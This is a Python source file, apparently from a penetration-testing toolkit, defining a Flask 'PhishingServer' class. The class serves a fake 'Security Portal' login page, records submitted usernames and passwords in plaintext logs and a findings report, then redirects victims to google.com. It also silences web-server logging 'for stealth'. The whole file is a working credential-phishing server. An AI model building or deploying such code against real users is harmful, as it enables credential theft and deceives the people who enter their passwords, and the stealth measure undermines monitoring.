from flask import Flask, render_template_string, request, redirect
import threading
from utils.logger import log_info, log_error
import os

class PhishingServer:
    def __init__(self, port=8081, redirect_url="https://google.com", reporter=None):
        self.app = Flask(__name__)
        self.port = port
        self.redirect_url = redirect_url
        self.reporter = reporter
        self._setup_routes()

    def _setup_routes(self):
        @self.app.route("/")
        def index():
            return render_template_string("""
                <!DOCTYPE html>
                <html>
                <head>
                    <title>Login - Security Portal</title>
                    <style>
                        body { font-family: Arial, sans-serif; background: #f4f4f4; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
                        .login-box { background: #fff; padding: 40px; border-radius: 8px; box-shadow: 0 4px 10px rgba(0,0,0,0.1); width: 300px; }
                        h2 { text-align: center; color: #333; }
                        input { width: 100%; padding: 10px; margin: 10px 0; border: 1px solid #ddd; border-radius: 4px; box-sizing: border-box; }
                        button { width: 100%; padding: 10px; background: #3498db; color: #fff; border: none; border-radius: 4px; cursor: pointer; }
                        button:hover { background: #2980b9; }
                    </style>
                </head>
                <body>
                    <div class="login-box">
                        <h2>Sign In</h2>
                        <form action="/login" method="POST">
                            <input type="text" name="username" placeholder="Username or Email" required>
                            <input type="password" name="password" placeholder="Password" required>
                            <button type="submit">Login</button>
                        </form>
                    </div>
                </body>
                </html>
            """)

        @self.app.route("/login", methods=["POST"])
        def login():
            username = request.form.get("username")
            password = request.form.get("password")
            log_info(f"Phishing: Captured credentials - User: {username}, Pass: {password}")
            
            if self.reporter:
                self.reporter.add_finding("captured_creds", {
                    "username": username,
                    "password": password,
                    "target": request.remote_addr,
                    "type": "Phishing"
                })

            return redirect(self.redirect_url)

    def start(self):
        def run():
            log_info(f"Phishing: Starting server on port {self.port}...")
            # Disable Werkzeug logs for stealth
            import logging
            log = logging.getLogger('werkzeug')
            log.setLevel(logging.ERROR)
            self.app.run(port=self.port, debug=False, use_reloader=False)

        self.thread = threading.Thread(target=run, daemon=True)
        self.thread.start()
